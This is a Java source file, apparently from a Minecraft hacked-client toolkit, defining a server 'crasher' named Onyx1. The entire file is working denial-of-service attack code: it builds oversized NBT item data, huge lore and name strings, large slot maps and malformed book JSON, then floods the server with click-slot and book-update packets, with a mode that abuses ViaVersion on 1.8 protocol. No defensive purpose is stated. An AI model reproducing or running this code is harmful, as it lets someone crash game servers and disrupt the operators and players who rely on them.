package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.BookUpdateC2SPacket;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Optional;

public class Onyx1 implements Crasher {
    private static final String METHOD_NAME = "Onyx1";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        String mode = args[3].toLowerCase(Locale.ROOT);
        int size = Integer.parseInt(args[4]);
        setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        NbtCompound comp = new NbtCompound();
        Int2ObjectMap<ItemStack> int2objectmap = new Int2ObjectOpenHashMap<>();

        new Thread(() -> {
            try {
                switch (mode) {
                    case "comp" -> {
                        NbtCompound finalComp = new NbtCompound();
                        for (int j = 0; j < size; j++) comp.put("xynis-viaver-exploit" + j, finalComp);
                        ItemStack is = new ItemStack(Items.CHERRY_CHEST_BOAT);
                        is.setNbt(comp);
                        for (int i = 0; i < packets; i++)
                            PacketHelper.send(new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.PICKUP_ALL, is, int2objectmap));
                    }
                    case "display" -> {
                        NbtList lore = new NbtList();
                        String longSpam = "X\nY\nN\nI\nS\n\n".repeat(size) + "X\nY\nN\nI\nS\n\n".repeat(size);
                        NbtString loreLine = NbtString.of(longSpam);
                        for (int i = 0; i < 4; ++i) lore.add(loreLine);
                        NbtCompound display = new NbtCompound();
                        display.put("Name", NbtString.of(longSpam));
                        display.put("Lore", lore);
                        comp.put("display", display);
                        ItemStack is = new ItemStack(Items.CHERRY_CHEST_BOAT);
                        is.setNbt(comp);
                        for (int i = 0; i < 10; ++i) int2objectmap.put(i, is);
                        for (int i = 0; i < packets; i++)
                            PacketHelper.send(new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.PICKUP_ALL, is, int2objectmap));
                    }
                    case "map" -> {
                        ItemStack stack = new ItemStack(Items.BEDROCK);
                        for (int i = 0; i < size; i++) int2objectmap.put(i, stack);
                        for (int i = 0; i < packets; i++)
                            PacketHelper.send(new ClickSlotC2SPacket(0, 0, 1, 1, SlotActionType.PICKUP_ALL, stack, int2objectmap));
                    }
                    case "invalid" -> {
                        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
                        if (protocol == 47) {
                            List<String> pages = new ArrayList<>();
                            String invalidJson = "{text:" + "X\nY\nN\nI\nS\n\n".repeat(size) + "X\nY\nN\nI\nS\n\n".repeat(size) + "}";
                            for (int i = 0; i < 100; i++) pages.add(invalidJson);
                            for (int i = 0; i < packets; i++) {
                                PacketHelper.send(new BookUpdateC2SPacket(0, pages, Optional.empty()));
                                Thread.sleep(2000L);
                            }
                        } else {
                            msgHelper.sendMessage("To use " + getName() + " you must be using &cVersion 1.8.x&7, and your current protocol is &c" + protocol, true);
                        }
                    }
                }
            } catch (InterruptedException ignored) {}
        }).start();

        setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "Packets[1], Mode[Map], NBTPower[16000]"; }
    @Override public String getDescription() { return "Overflow Warning Spammer [PE/ViaVer Abuser]"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Power", OptionType.INTEGER),
            new OptionUtil("Mode", OptionType.LIST, new String[]{"Comp","Display","Map","Invalid"}),
            new OptionUtil("Size", OptionType.INTEGER)
        );
    }
}
